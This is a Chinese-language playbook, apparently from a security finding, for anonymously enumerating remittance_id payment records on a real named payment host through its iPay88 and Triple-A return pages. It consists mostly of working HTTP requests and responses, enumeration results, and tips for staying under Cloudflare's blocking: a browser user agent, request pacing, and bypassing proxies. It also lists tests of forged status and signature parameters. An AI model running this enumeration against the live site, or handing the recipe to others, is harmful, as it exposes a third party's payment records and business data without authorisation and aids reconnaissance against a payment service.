# SEAGM 支付网关返回页 remittance_id 状态 oracle（iPay88 / Triple-A 双网关）

## 前置
- 目标存在第三方支付通道的返回/回调落地页，形如 `/ipay88/return`、`/triplea/return`。
- 零凭据：无 Cookie、无 Authorization、无签名、无 Referer 要求。
- 执行机若挂代理会改写响应（该主机经平台代理 HTTPS 握手 EOF），必须 `curl --noproxy '*'`；前置 Cloudflare，串行 ≥1.1s、带浏览器 UA。

## A. iPay88 门 `/ipay88/return`

### 1) 已支付记录
```
GET /ipay88/return?remittance_id=99999 HTTP/2
Host: pay.seagm.com
User-Agent: <browser UA>
Accept: */*
```
```
HTTP/2 302
location: https://pay.seagm.com/seagm/success?remittance_id=99999&flag=online&msg=Payment+Completed.
```

### 2) 处理中记录
```
GET /ipay88/return?remittance_id=1000 HTTP/2
Host: pay.seagm.com
```
```
HTTP/2 302
location: https://pay.seagm.com/seagm/process?remittance_id=1000&flag=online&msg=Payment+processing.
```

### 3) 不存在的记录（枚举基线）
```
GET /ipay88/return?remittance_id=123457 HTTP/2
Host: pay.seagm.com
```
```
HTTP/2 500
Page is temporarily unavailable
```

### 4) 阴性对照：附加入参不改变结果
```
GET /ipay88/return?remittance_id=123456&Status=1&Amount=100&Currency=USD HTTP/2
```
→ 302，跳转与只传 remittance_id 一致，未出现新的状态变化。

### 5) 关联入口回显参数
```
GET /failed?remittance_id=1 HTTP/2
```
→ `302 /error?trade_id=0&msg=Invalid+msg&remittance_id=1&from=failed`（入参原样拼进 Location，仅回显，无额外数据）。

## B. Triple-A 门 `/triplea/return`（同主机、同机理、独立网关门）

### 1) 三态
```
GET /triplea/return?remittance_id=99999   → 302 location: .../seagm/success?remittance_id=99999&flag=online&msg=Payment Completed.
GET /triplea/return?remittance_id=1000    → 302 location: .../seagm/process?remittance_id=1000&flag=online&msg=Payment processing.
GET /triplea/return?remittance_id=123457  → 500 "Page is temporarily unavailable"（31B）
```

### 2) 无验签 / 无来源校验 / 无方法门
```
GET /triplea/return?remittance_id=99999&status=failed&amount=1&currency=USD&sign=deadbeef&from=triplea&msg=HACKED&flag=EVILMARK
```
→ 302，Location 与无附加参数基线逐字节相同（`flag=online&msg=` 为服务端固定文案，请求参数不入 Location）。
`POST / PUT / DELETE / HEAD /triplea/return?remittance_id=99999` → 同样 302 success。

### 3) 批量枚举观测（只读）
- 30 个随机 id 中 7 个命中 302（10250/15000/20111/25000/33333/44444/55000 = Completed）；
- 2000 = processing；100000/100001/100002/123456/1234567/314159 = Completed；
- 1–999、1001–1009、2001–2005、123457、271828、777777 = 500；
- 25000/55000/100001 各 3 轮复测状态完全稳定；约 120 次请求未见限速。
- 命中 id 集中于整数/重复数字型，疑含测试或种子记录，**不能据此证明有机用户交易的精确条数**。

### 4) 同网关已封板（负结论，别再投入）
```
POST/GET /triplea/query    → 恒 200 49B {"code":500100,"message":"Invalid authorization"}（12 种载体/形态）
GET      /triplea/callback → 恒 500 31B（11 种形态，验签不可观测）
```

## 判据
| 观测 | 含义 |
|---|---|
| 302 → `/seagm/success`，msg=Payment Completed | 记录存在且支付完成 |
| 302 → `/seagm/process`，msg=Payment processing | 记录存在且处理中 |
| 500 异常页 | 记录不存在 |
| 403 / CF 挑战 | 被 WAF 拦，不算阴性 |

连续 ≥3 轮重复同一组 id 结果完全稳定，可排除抖动。

## 影响与边界
- 可匿名顺序枚举 remittance_id，得到全站支付单的存在性与状态分布（业务规模/转化率侧信道）。
- 未取得金额、卡信息、持卡人、商户号；未观察到通过该入口改写支付状态（附加 status/amount/sign 无效）→ 按 Low 记。
- 不要对真实交易尝试改状态；只做只读探测。

## 失败常见原因
- 走代理/透明代理导致状态码与 Location 被改写（本主机 HTTPS 握手 EOF）→ 必须 `--noproxy '*'`。
- 不带 UA 或突发高频 → Cloudflare 403，被误判成「记录不存在」。
- 只发一次就看 500 → 抖动误判，应 ≥3 轮。
- 想用 POST/附加参数「改写支付状态」→ 已证否，无方法门、无参数门。
